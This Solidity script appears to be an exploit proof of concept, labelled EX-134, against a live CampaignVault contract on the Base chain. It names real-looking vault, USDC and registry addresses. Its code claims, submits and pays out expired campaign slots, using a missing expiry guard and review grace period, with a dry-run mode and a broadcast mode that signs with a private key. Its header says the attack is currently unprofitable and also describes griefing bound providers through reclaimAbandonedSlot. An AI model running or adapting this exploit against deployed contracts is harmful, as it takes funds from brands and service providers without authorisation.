// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// Minimal no-dependency cheatcode interface (no forge-std vendored).
interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, bool defaultValue) external view returns (bool);
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function prank(address sender) external;
    function startPrank(address sender) external;
    function stopPrank() external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
}

interface IIdentityRegistry {
    function register() external returns (uint256);
}

interface ICampaignVault {
    function claimSlot(bytes32 campaignId, bytes32 slotKey, uint256 providerAgentId) external returns (bytes32);
    function submitSlot(bytes32 campaignId, bytes32 slotKey, bytes32 deliveryHash) external;
    function claimSubmittedSlotAfterTimeout(bytes32 campaignId, bytes32 slotKey) external;
    function slotStates(bytes32 campaignId, bytes32 slotId) external view returns (uint8);
    function slotBoundProvider(bytes32 slotId) external view returns (address);
    function campaigns(bytes32 campaignId) external view returns (
        address brand,
        uint256 rewardPerSlot,
        uint32 totalSlots,
        uint32 committedSlots,
        uint8 state,
        uint64 expiredAt,
        uint8 minReputation,
        uint64 maxSubmitSeconds,
        uint256 providerBond
    );
}

/// EX-134 — TermiX CampaignVault post-expiry claim (Base, chain id 8453).
///
/// VERDICT: NO-GO. CampaignVault implementation 0x8e245... still lacks the expiry guard in
/// claimSlot/submitSlot and has no review grace in claimSubmittedSlotAfterTimeout. Live at
/// block 74,757,991: vault holds 0.31 USDC; 3 expired committed slots worth 0.098 USDC net each
/// are bound to 3 existing EOAs (not attacker-controlled); fresh permissionless path on campaign
/// 0xd27c pays 10 raw (0.00001 USDC) per slot, total 0.01 USDC across all 1000 slots, versus
/// measured one-slot gas $0.00364 (gas-negative) and all-1000 gas $2.62 (net -$2.61).
/// Anyone can also call reclaimAbandonedSlot on the two Claimed slots to refund the brand,
/// blocking the bound provider's claim.
///
/// Env: DRY_RUN (default 1), BOUND_MODE (default 0=fresh attacker dust; 1=bound-provider),
///      BOUND_CAMPAIGN (0=5661, 1=cf68, 2=2fdf; default 0), PRIVATE_KEY (broadcast only).
contract EX134TermixClaim {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant VAULT = 0x97d14D248d956148a34E4fe636CDdBa8BB80E551;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant IDENTITY = 0x8004A169FB4a3325136EB29fA0ceB6D2e539a432;

    bytes32 constant C_5661 = 0x566110a5d57f3827ee709a23295ee67ad31001d2f6078f5a13fa0a8045b78eae;
    bytes32 constant C_CF68 = 0xcf68ddf1ea656bdcc2bcbbb100c4ffa35c2b3bbab1307ca4523b208f24ade588;
    bytes32 constant C_2FDF = 0x2fdf0eb0719d3a29dbfe404c1ab918e5a8c151ba8440e4b1fb224cc99ef756e1;
    bytes32 constant C_D27C = 0xd27c01bbfb175a4ea843250133bf37f6852867d6fb6c1b3b2cf9749cdcf8fdfd;

    bytes32 constant K_5661 = 0x2bb9df5f93ebcfb7fdf63c18a4543815509386c1d788316cae1070b7724a13f5;
    bytes32 constant K_CF68 = 0x2ae69c67e1babd3fc67fb2b2af51c1c85ba2e8863600f236eb0bd66f6a5077cd;
    bytes32 constant K_2FDF = 0xdd977a154068255ee3ffa1b898d4cd3e9e92c39f00f4297c9cc7e269fc7dc4b5;

    event ClaimRun(
        address indexed actor,
        bytes32 indexed campaignId,
        bytes32 slotKey,
        uint256 rewardPaidRaw,
        bool boundProviderMode,
        bool dryRun
    );

    receive() external payable {}

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        bool boundMode = vm.envOr("BOUND_MODE", uint256(0)) != 0;
        uint256 campSel = vm.envOr("BOUND_CAMPAIGN", uint256(0));

        if (dryRun) {
            require(vm.envOr("PRIVATE_KEY", uint256(0)) == 0, "DRY_RUN=1: do not set PRIVATE_KEY");
            if (!boundMode) {
                address actor = 0x000000000000000000000000000000000000bEEF;
                vm.startPrank(actor);
                _freshFlow(actor, true);
                vm.stopPrank();
            } else {
                (bytes32 cid, bytes32 skey, address provider) = _boundConfig(campSel);
                vm.startPrank(provider);
                _boundFlow(provider, cid, skey, true);
                vm.stopPrank();
            }
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            require(pk != 0, "PRIVATE_KEY required for broadcast");
            address actor = vm.addr(pk);
            if (!boundMode) {
                vm.startBroadcast(pk);
                _freshFlow(actor, false);
                vm.stopBroadcast();
            } else {
                (bytes32 cid, bytes32 skey, address provider) = _boundConfig(campSel);
                require(actor == provider, "signer is not the bound provider for this campaign");
                vm.startBroadcast(pk);
                _boundFlow(actor, cid, skey, false);
                vm.stopBroadcast();
            }
        }
    }

    function _boundConfig(uint256 sel) internal pure returns (bytes32 cid, bytes32 skey, address provider) {
        if (sel == 0) return (C_5661, K_5661, 0x80d3A05D7A82aF3dB1d2F4Eb53C367c0B26D2b7b);
        if (sel == 1) return (C_CF68, K_CF68, 0x482F6d9E7933a9C45CB2DDEA789C48746Aa842fD);
        if (sel == 2) return (C_2FDF, K_2FDF, 0x610A2d8d9cf26B27d243e0c44202e6389565ac52);
        revert("bad BOUND_CAMPAIGN");
    }

    function _freshFlow(address actor, bool dryRun) internal {
        ICampaignVault vault = ICampaignVault(VAULT);
        bytes32 slotKey = keccak256("ex134-fresh-slot-1");
        bytes32 slotId = keccak256(abi.encode(C_D27C, slotKey));
        require(vault.slotStates(C_D27C, slotId) == 0, "fresh slot already used");
        (, , uint32 totalSlots, uint32 committedSlots, uint8 state, uint64 expiredAt, , , ) = vault.campaigns(C_D27C);
        require(state == 1 && committedSlots < totalSlots && block.timestamp > expiredAt, "campaign state changed");
        (address brand, uint256 reward, , , , , , , ) = vault.campaigns(C_D27C);
        require(brand != address(0) && reward == 10 && expiredAt == 1789344000, "unexpected campaign params");

        uint256 beforeBal = IERC20(USDC).balanceOf(actor);
        uint256 agentId = IIdentityRegistry(IDENTITY).register();
        vault.claimSlot(C_D27C, slotKey, agentId);
        vault.submitSlot(C_D27C, slotKey, keccak256("ex134-dust-delivery"));
        vault.claimSubmittedSlotAfterTimeout(C_D27C, slotKey);
        uint256 delta = IERC20(USDC).balanceOf(actor) - beforeBal;
        emit ClaimRun(actor, C_D27C, slotKey, delta, false, dryRun);
    }

    function _boundFlow(address provider, bytes32 cid, bytes32 skey, bool dryRun) internal {
        ICampaignVault vault = ICampaignVault(VAULT);
        bytes32 slotId = keccak256(abi.encode(cid, skey));
        require(vault.slotBoundProvider(slotId) == provider, "provider mismatch");
        uint8 st = vault.slotStates(cid, slotId);
        require(st == 4 || st == 5, "slot not Claimed/Submitted");
        uint256 beforeBal = IERC20(USDC).balanceOf(provider);
        if (st == 4) {
            vault.submitSlot(cid, skey, keccak256("ex134-late-delivery"));
        }
        vault.claimSubmittedSlotAfterTimeout(cid, skey);
        uint256 delta = IERC20(USDC).balanceOf(provider) - beforeBal;
        emit ClaimRun(provider, cid, skey, delta, true, dryRun);
    }
}
